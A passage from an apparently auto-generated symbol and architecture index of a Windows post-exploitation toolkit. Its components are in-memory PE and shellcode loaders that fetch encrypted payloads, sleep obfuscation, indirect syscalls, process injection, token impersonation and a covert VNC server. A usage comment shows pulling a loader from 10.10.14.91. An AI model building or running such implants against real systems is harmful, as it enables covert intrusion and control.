"signature": "static unsigned char* emit_mov_rdx_imm64(unsigned char* p, unsigned long long v)"}, {"kind": "function", "line": 136, "name": "emit_mov_r8_imm64", "signature": "static unsigned char* emit_mov_r8_imm64(unsigned char* p, unsigned long long v)"}, {"kind": "function", "line": 141, "name": "emit_mov_dword_rcx_imm32", "signature": "static unsigned char* emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v)"}, {"kind": "function", "line": 146, "name": "emit_mov_ptr_rdx_rax", "signature": "static unsigned char* emit_mov_ptr_rdx_rax(unsigned char* p)"}, {"kind": "function", "line": 150, "name": "emit_xor_eax_eax", "signature": "static unsigned char* emit_xor_eax_eax(unsigned char* p)"}, {"kind": "function", "line": 154, "name": "emit_call_rax", "signature": "static unsigned char* emit_call_rax(unsigned char* p)"}, {"kind": "function", "line": 159, "name": "persist_page", "signature": "static unsigned char* persist_page(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD))"}, {"doc": "Allocate persistent copies of the command line + argv values and build position-fixed stubs. Called while the COFF sections are still alive.", "kind": "function", "line": 167, "name": "build_persistent_hooks", "signature": "static BOOL build_persistent_hooks(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD..."}, {"kind": "function", "line": 236, "name": "build_thread_trampoline", "signature": "static void build_thread_trampoline(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWOR..."}, {"kind": "function", "line": 254, "name": "my_strcpy", "signature": "static void my_strcpy(char* dst, const char* src)"}, {"kind": "function", "line": 259, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 268, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      char* host, int* port, ch..."}, {"doc": "================================ HOOKS ================================", "kind": "function", "line": 312, "name": "hookGetCommandLineW", "signature": "LPWSTR hookGetCommandLineW()"}, {"kind": "function", "line": 313, "name": "hookGetCommandLineA", "signature": "LPSTR hookGetCommandLineA()"}, {"kind": "function", "line": 314, "name": "hook__p___argv", "signature": "char*** __cdecl hook__p___argv(void)"}, {"kind": "function", "line": 315, "name": "hook__p___wargv", "signature": "wchar_t*** __cdecl hook__p___wargv(void)"}, {"kind": "function", "line": 316, "name": "hook__p___argc", "signature": "int* __cdecl hook__p___argc(void)"}, {"kind": "function", "line": 318, "name": "hook__wgetmainargs", "signature": "int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 324, "name": "hook__getmainargs", "signature": "int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 330, "name": "hookexit", "signature": "int __cdecl hookexit(int status)"}, {"kind": "function", "line": 341, "name": "hookExitProcess", "signature": "void __stdcall hookExitProcess(UINT statuscode)"}, {"doc": "================================ MASCARADA ================================", "kind": "function", "line": 348, "name": "masqueradeCmdline", "signature": "void masqueradeCmdline()"}, {"doc": "================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================", "kind": "function", "line": 445, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 457, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 467, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 524, "name": "my_stricmp", "signature": "my_stricmp(func_name, \"exit\") == 0 ||\n                    my_stricmp(func_name, \"_Exit\") == 0 ||\n..."}, {"kind": "function", "line": 545, "name": "section_protection", "signature": "static DWORD section_protection(DWORD ch)"}, {"kind": "function", "line": 559, "name": "ApplyRelocations", "signature": "static BOOL ApplyRelocations(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta)"}, {"kind": "function", "line": 592, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ DESCARGA ================================", "kind": "function", "line": 761, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ AES DECRYPT ================================", "kind": "function", "line": 954, "name": "DecryptAES", "signature": "void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)"}, {"doc": "================================ FUNCIÓN PRINCIPAL BOF ================================", "kind": "function", "line": 1023, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Licensed under the AGPLv3 plus the NOAI terms of the AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI License (AGPL-NOAI-1.0). See the LICENSE file in this repository for the complete terms.  define WIN32_LEAN_AND_MEAN include <windows.h> include \"beacon.h\" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 21, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 22, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 12, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 39, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 42, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 57, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 58, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 59, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 60, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 62, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 63, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 64, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 65, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 66, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 67, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 68, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "loader_fluc.c", "kind": "module", "label": "loader_fluc.c", "language": "c", "sha256": "099ecd1b8cb0b5a0", "symbol_count": 85, "symbols": [{"kind": "struct", "line": 47, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS ================================", "kind": "struct", "line": 89, "name": "DATA"}, {"kind": "struct", "line": 90, "name": "SLEEP_HOOK"}, {"kind": "struct", "line": 91, "name": "FLUX_CTX"}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "kind": "type_alias", "line": 19, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 20, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 21, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 22, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 23, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 24, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 25, "name": "LPCWSTR", "signature": "typedef const wchar_t* LPCWSTR;"}, {"kind": "type_alias", "line": 26, "name": "LPWSTR", "signature": "typedef wchar_t* LPWSTR;"}, {"kind": "type_alias", "line": 27, "name": "LPCSTR", "signature": "typedef const char* LPCSTR;"}, {"kind": "type_alias", "line": 28, "name": "LPSTR", "signature": "typedef char* LPSTR;"}, {"kind": "type_alias", "line": 29, "name": "LONG", "signature": "typedef long LONG;"}, {"kind": "type_alias", "line": 30, "name": "DWORD", "signature": "typedef unsigned long DWORD;"}, {"kind": "type_alias", "line": 31, "name": "WORD", "signature": "typedef unsigned short WORD;"}, {"kind": "type_alias", "line": 32, "name": "LPVOID", "signature": "typedef void* LPVOID;"}, {"kind": "type_alias", "line": 33, "name": "HANDLE", "signature": "typedef void* HANDLE;"}, {"kind": "type_alias", "line": 34, "name": "BOOL", "signature": "typedef int BOOL;"}, {"kind": "type_alias", "line": 35, "name": "UINT", "signature": "typedef unsigned int UINT;"}, {"kind": "type_alias", "line": 36, "name": "DWORD_PTR", "signature": "typedef unsigned long long DWORD_PTR;"}, {"kind": "type_alias", "line": 37, "name": "LPDWORD", "signature": "typedef DWORD* LPDWORD;"}, {"kind": "type_alias", "line": 38, "name": "LPBYTE", "signature": "typedef BYTE* LPBYTE;"}, {"kind": "type_alias", "line": 39, "name": "LPCVOID", "signature": "typedef const void* LPCVOID;"}, {"kind": "type_alias", "line": 40, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 41, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 42, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 43, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 44, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 45, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 46, "name": "LPDWORD_PTR", "signature": "typedef DWORD_PTR* LPDWORD_PTR;"}, {"kind": "type_alias", "line": 47, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"doc": "================================ AUX CRT-FREE ================================", "kind": "function", "line": 104, "name": "my_memcpy", "signature": "static void* my_memcpy(void* d, const void* s, SIZE_T n)"}, {"kind": "function", "line": 105, "name": "my_stricmp", "signature": "static int my_stricmp(const char* a, const char* b)"}, {"doc": "================================ VEH ================================", "kind": "function", "line": 110, "name": "VEH", "signature": "static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)"}, {"doc": "================================ TRAMPOLIN + HOOK SLEEP (sin remove/reinstall) ================================", "kind": "function", "line": 134, "name": "InstallHook", "signature": "static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)"}, {"kind": "function", "line": 149, "name": "RemoveHook", "signature": "static void RemoveHook(BYTE* target, BYTE* backup)"}, {"kind": "function", "line": 156, "name": "flux_encrypt", "signature": "static void flux_encrypt(void)"}, {"kind": "function", "line": 168, "name": "flux_decrypt", "signature": "static void flux_decrypt(void)"}, {"kind": "function", "line": 180, "name": "HookedSleep", "signature": "static void WINAPI HookedSleep(DWORD ms)"}, {"doc": "================================ PE LOADER (YA LO TENÍAS) ================================", "kind": "function", "line": 202, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 213, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 222, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 272, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 278, "name": "patch_sleep_import", "signature": "static int patch_sleep_import(PVOID modulePtr, void *hook)"}, {"kind": "function", "line": 308, "name": "section_protection_fluc", "signature": "static DWORD section_protection_fluc(DWORD ch)"}, {"kind": "function", "line": 322, "name": "ApplyRelocations_fluc", "signature": "static BOOL ApplyRelocations_fluc(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta)"}, {"kind": "function", "line": 355, "name": "find_host_text", "signature": "static void find_host_text(LPVOID* outAddr, SIZE_T* outSize)"}, {"kind": "function", "line": 384, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ AES DECRYPT (YA LO TENÍAS) ================================", "kind": "function", "line": 540, "name": "DecryptAES", "signature": "void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)"}, {"doc": "================================ DOWNLOAD (YA LO TENÍAS) ================================", "kind": "function", "line": 584, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ PARSER ARGS ================================", "kind": "function", "line": 673, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO..."}, {"doc": "================================ GO ================================", "kind": "function", "line": 702, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS (BOF) ================================", "kind": "variable", "line": 68, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 69, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 70, "name": "__imp_VirtualAlloc", "signature": "extern PVOID __imp_VirtualAlloc;"}, {"kind": "variable", "line": 71, "name": "__imp_VirtualFree", "signature": "extern PVOID __imp_VirtualFree;"}, {"kind": "variable", "line": 72, "name": "__imp_VirtualProtect", "signature": "extern PVOID __imp_VirtualProtect;"}, {"kind": "variable", "line": 73, "name": "__imp_Sleep", "signature": "extern PVOID __imp_Sleep;"}, {"kind": "variable", "line": 74, "name": "__imp_CreateThread", "signature": "extern PVOID __imp_CreateThread;"}, {"kind": "variable", "line": 75, "name": "__imp_WaitForSingleObject", "signature": "extern PVOID __imp_WaitForSingleObject;"}, {"kind": "variable", "line": 76, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 77, "name": "__imp_MultiByteToWideChar", "signature": "extern PVOID __imp_MultiByteToWideChar;"}, {"kind": "variable", "line": 78, "name": "__imp_WideCharToMultiByte", "signature": "extern PVOID __imp_WideCharToMultiByte;"}, {"kind": "variable", "line": 79, "name": "__imp_LocalAlloc", "signature": "extern PVOID __imp_LocalAlloc;"}, {"kind": "variable", "line": 80, "name": "__imp_LocalFree", "signature": "extern PVOID __imp_LocalFree;"}, {"kind": "variable", "line": 81, "name": "__imp_RtlZeroMemory", "signature": "extern PVOID __imp_RtlZeroMemory;"}, {"kind": "variable", "line": 82, "name": "__imp_RtlCopyMemory", "signature": "extern PVOID __imp_RtlCopyMemory;"}, {"kind": "variable", "line": 83, "name": "__imp_GetCurrentProcess", "signature": "extern PVOID __imp_GetCurrentProcess;"}, {"kind": "variable", "line": 84, "name": "__imp_GetModuleHandleA", "signature": "extern PVOID __imp_GetModuleHandleA;"}, {"kind": "macro", "line": 12, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 49, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 50, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 52, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 53, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 54, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 55, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 57, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 58, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 59, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 60, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 61, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 62, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 63, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "shellcodeloader.c", "kind": "module", "label": "shellcodeloader.c", "language": "c", "sha256": "ba887bde4736a860", "symbol_count": 41, "symbols": [{"kind": "struct", "line": 30, "name": "_CLIENT_ID"}, {"kind": "struct", "line": 35, "name": "_UNICODE_STRING"}, {"kind": "struct", "line": 41, "name": "_OBJECT_ATTRIBUTES"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "struct", "line": 62, "name": "_PEB_LDR_DATA"}, {"kind": "struct", "line": 68, "name": "_LDR_MODULE"}, {"kind": "struct", "line": 84, "name": "_PEB"}, {"doc": "================================ DESCARGA (reutilizada de tu loader) ================================", "kind": "struct", "line": 234, "name": "DATA"}, {"doc": "================================ TIPOS NECESARIOS ================================", "kind": "type_alias", "line": 25, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif", "kind": "type_alias", "line": 29, "name": "UniqueProcess", "signature": "typedef struct _CLIENT_ID { PVOID UniqueProcess;"}, {"kind": "type_alias", "line": 34, "name": "Length", "signature": "typedef struct _UNICODE_STRING { USHORT Length;"}, {"kind": "type_alias", "line": 40, "name": "Length", "signature": "typedef struct _OBJECT_ATTRIBUTES { ULONG Length;"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "type_alias", "line": 62, "name": "Reserved1", "signature": "typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];"}, {"kind": "type_alias", "line": 67, "name": "InLoadOrderModuleList", "signature": "typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;"}, {"kind": "type_alias", "line": 83, "name": "Reserved1", "signature": "typedef struct _PEB { BYTE Reserved1[2];"}, {"kind": "type_alias", "line": 238, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 102, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 109, "name": "my_strlen", "signature": "static int my_strlen(const char* str)"}, {"kind": "function", "line": 115, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 124, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      DWORD* pid, char* dll, ch..."}, {"doc": "================================ HASHING FNV-1a ================================", "kind": "function", "line": 164, "name": "HashStringFowlerNollVoVariant1aA", "signature": "ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)"}, {"kind": "function", "line": 173, "name": "HashStringFowlerNollVoVariant1aW", "signature": "ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)"}, {"doc": "================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================", "kind": "function", "line": 185, "name": "_GetModuleHandle", "signature": "HMODULE _GetModuleHandle(ULONG dllHash)"}, {"kind": "function", "line": 202, "name": "_GetProcAddress", "signature": "FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)"}, {"kind": "function", "line": 248, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ SYSCALLS INDIRECTOS ================================", "kind": "function", "line": 371, "name": "find_syscall_gadget", "signature": "static BYTE* find_syscall_gadget(HMODULE mod)"}, {"kind": "function", "line": 391, "name": "get_ssn", "signature": "static DWORD get_ssn(BYTE* fn)"}, {"kind": "function", "line": 401, "name": "build_indirect_stub", "signature": "static void* build_indirect_stub(BYTE* buf, DWORD ssn, void* gadget)"}, {"doc": "================================ BÚSQUEDA DE MEMORY HOLE ================================", "kind": "function", "line": 417, "name": "findMemoryHole", "signature": "UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size, void* ntAlloc)"}, {"doc": "================================ FUNCIÓN PRINCIPAL ================================", "kind": "function", "line": 442, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 19, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 20, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 12, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 27, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 50, "name": "InitializeObjectAttributes", "signature": "#define InitializeObjectAttributes(p, n, a, r, s)"}, {"kind": "macro", "line": 240, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 241, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 242, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 243, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 244, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 245, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 246, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "sudo.c", "kind": "module", "label": "sudo.c", "language": "c", "sha256": "f6aac5e5866b2ad2", "symbol_count": 13, "symbols": [{"kind": "struct", "line": 30, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 29, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 43, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 56, "name": "args_request_revert", "signature": "static int args_request_revert(const char* args, int alen)"}, {"kind": "function", "line": 73, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 21, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 22, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 23, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 24, "name": "__imp_FreeLibrary", "signature": "extern PVOID __imp_FreeLibrary;"}, {"kind": "variable", "line": 25, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 26, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"kind": "macro", "line": 16, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 28, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}], "type": "CodePropertyGraph", "version": "1.0"}
```

---

## Architecture Reference

### C (8 files)

#### `desktop_vnc.c`
**Path:** `desktop_vnc.c`

**Functions:**
- `heap_get` (line 145) `static void *heap_get(SIZE_T size)`
- `heap_drop` (line 151) `static void heap_drop(void *ptr)`
- `memzero` (line 157) `static void memzero(void *dst, SIZE_T len)`
- `close_handle` (line 164) `static void close_handle(HANDLE handle)`
- `rows_differ` (line 170) `static int rows_differ(const unsigned short *a, const unsigned short *b, int words)`
- `load_module` (line 180) `static void *load_module(const char *name)`
- `proc_addr` (line 185) `static void *proc_addr(void *module, const char *name)`
- `fill_api` (line 192) `static void fill_api(api_t *api)`
- `b64_encode` (line 219) `static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)`
- `emit_b64` (line 250) `static void emit_b64(const unsigned char *data, int len, const char *header)`
- `rle_gray` (line 281) `static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)`
- `append_str` (line 298) `static void append_str(char **cursor, const char *text)`
- `append_int` (line 304) `static void append_int(char **cursor, int value)`
- `parse_tokens` (line 322) `static void parse_tokens(const char *args, char tokens[8][32], int *token_count)`
- `token_int` (line 341) `static int token_int(const char *token, int fallback)`
- `go_snap` (line 358) `static void go_snap(const char *args)`
- `rgb565_capture` (line 506) `static void rgb565_capture(vnc_ctx_t *ctx)`
- `sock_send_all` (line 563) `static int sock_send_all(SOCKET sock, const char *data, int len)`
- `sock_recv_fill` (line 576) `static int sock_recv_fill(SOCKET sock, char *buffer, int len)`
- `put_u16` (line 589) `static void put_u16(char *dst, int value)`
- `put_u32` (line 595) `static void put_u32(char *dst, int value)`
- `bitrev8` (line 603) `static unsigned char bitrev8(unsigned char b)`
- `make_event_name` (line 611) `static void make_event_name(char *out, int cap)`
- `vnc_des_encrypt` (line 626) `static int vnc_des_encrypt(const char *password, const unsigned char challenge[16], unsigned char...`
- `random_challenge` (line 672) `static void random_challenge(unsigned char out[16])`
- `gen_password` (line 687) `static void gen_password(char out[9])`
- `rfb_handshake` (line 700) `static int rfb_handshake(SOCKET client, vnc_ctx_t *ctx)`
- `send_framebuffer_update` (line 775) `static void send_framebuffer_update(SOCKET client, vnc_ctx_t *ctx, int incremental)`
- `rfb_pointer_event` (line 838) `static void rfb_pointer_event(vnc_ctx_t *ctx, const char *msg, unsigned char *prev_mask)`
- `rfb_key_event` (line 868) `static void rfb_key_event(vnc_ctx_t *ctx, const char *msg)`
- `serve_client` (line 967) `static void serve_client(SOCKET client, vnc_ctx_t *ctx)`
- `vnc_server_thread` (line 1060) `static DWORD WINAPI vnc_server_thread(void *arg)`
- `go_serve` (line 1107) `static void go_serve(const char *args)`
- `go_stop` (line 1252) `static void go_stop(void)`
- `go` (line 1275) `void go(char *args, int alen)`
- `desktop` (line 13) `* watch the live desktop (MITRE T1021.005). * mode = view (default) or full (mouse + keyboard * injection, a documented lab capability). * stop signal the serve thread (named event) to exit. * * Every`
- `BeaconPrintf` (line 45) `extern void BeaconPrintf(int type, const char *fmt, ...);`
- `BofPinSections` (line 46) `extern void BofPinSections(void);`
- `short` (line 79) `typedef unsigned short (WINAPI *htons_t)(unsigned short);`
- `long` (line 80) `typedef unsigned long (WINAPI *htonl_t)(unsigned long);`
- `char` (line 675) `typedef unsigned char (WINAPI *pSystemFunction036)(void *, unsigned long);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 30) `#define WIN32_LEAN_AND_MEAN`
- `CALLBACK_OUTPUT` (line 34) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 35) `#define CALLBACK_ERROR`
- `DVNC_MAX_B64` (line 37) `#define DVNC_MAX_B64`
- `DVNC_CHUNK` (line 38) `#define DVNC_CHUNK`
- `DVNC_DEFAULT_PORT` (line 39) `#define DVNC_DEFAULT_PORT`
- `DVNC_DEFAULT_SCALE` (line 40) `#define DVNC_DEFAULT_SCALE`
- `DVNC_POLL_MS` (line 41) `#define DVNC_POLL_MS`
- `FIONBIO_IOCTL` (line 42) `#define FIONBIO_IOCTL`

**Structs:**
- `api_t` (line 105)
- `vnc_ctx_t` (line 128)

**Variables:**
- `__imp_WSAStartup` (line 48) `extern void *__imp_WSAStartup;`
- `__imp_WSASocketA` (line 49) `extern void *__imp_WSASocketA;`
- `__imp_bind` (line 50) `extern void *__imp_bind;`
- `__imp_listen` (line 51) `extern void *__imp_listen;`
- `__imp_accept` (line 52) `extern void *__imp_accept;`
- `__imp_send` (line 53) `extern void *__imp_send;`
- `__imp_recv` (line 54) `extern void *__imp_recv;`
- `__imp_closesocket` (line 55) `extern void *__imp_closesocket;`
- `__imp_htons` (line 56) `extern void *__imp_htons;`
- `__imp_htonl` (line 57) `extern void *__imp_htonl;`
- `__imp_select` (line 58) `extern void *__imp_select;`
- `__imp_ioctlsocket` (line 59) `extern void *__imp_ioctlsocket;`
- `__imp_LoadLibraryA` (line 60) `extern void *__imp_LoadLibraryA;`
- `__imp_GetModuleHandleA` (line 61) `extern void *__imp_GetModuleHandleA;`
- `__imp_GetProcAddress` (line 62) `extern void *__imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 63) `extern void *__imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 64) `extern void *__imp_VirtualFree;`
- `__imp_CreateThread` (line 65) `extern void *__imp_CreateThread;`
